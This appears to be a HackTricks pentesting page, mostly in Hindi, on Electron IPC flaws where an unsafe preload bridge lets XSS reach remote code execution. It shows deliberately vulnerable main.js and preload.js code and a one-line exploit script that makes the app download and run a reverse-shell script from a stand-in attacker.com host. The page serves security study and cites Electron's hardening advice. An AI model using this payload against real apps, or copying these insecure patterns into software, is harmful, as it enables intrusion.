# Electron contextIsolation RCE via IPC

{{#include ../../banners/hacktricks-training.md}}

Context isolation किसी unsafe preload bridge को safe नहीं बनाता। अगर preload renderer content के लिए privileged IPC expose करता है, तो XSS या compromised renderer उस bridge को call कर सकता है; RCE फिर संबंधित main-process handler के validation और capabilities पर निर्भर करता है। Electron हर operation के लिए एक narrow method expose करने, IPC senders को validate करने और raw IPC primitives को कभी expose न करने की सलाह देता है।<sup>[[3]](#references)[[4]](#references)</sup>

**इनमें से ज़्यादातर उदाहरण यहाँ से लिए गए हैं** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo)। अधिक जानकारी के लिए वीडियो देखें।<sup>[[1]](#references)</sup>

## उदाहरण 0

[https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) से लिया गया उदाहरण (उन slides में MS Teams को XSS से RCE तक exploit करने का पूरा उदाहरण है; यह बस एक बहुत ही बुनियादी उदाहरण है):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## उदाहरण 1

देखें कि `main.js` `getUpdate` को कैसे listen करता है और पास किए गए **किसी भी URL को download और execute** करेगा।\
यह भी देखें कि `preload.js` main से **किसी भी IPC** event को कैसे expose करता है।

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## उदाहरण 2

यदि preload `shell.openExternal` को scheme और destination validation के बिना उजागर करता है, तो renderer द्वारा नियंत्रित input पंजीकृत external handlers को लॉन्च कर सकता है। इससे code execution होगा या नहीं, यह platform, installed handlers, scheme और Electron version पर निर्भर करता है; इसे अपेक्षित `https:` destinations की स्पष्ट allowlist तक सीमित रखें।<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## उदाहरण 3

यदि preload main process के साथ अप्रतिबंधित संचार उपलब्ध कराता है, तो XSS मनमाने channel names और data भेज सकता है। इसका प्रभाव पंजीकृत IPC handlers और उनके authorization checks पर निर्भर करता है।

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [XSS और RCE के साथ आधुनिक Desktop apps की Hacking Workshop](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [मैंने Microsoft Teams को कैसे Hacked किया और Pwn2Own में $150,000 पाए](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — सुरक्षा जांच-सूची](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Context isolation और सुरक्षित API exposure](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
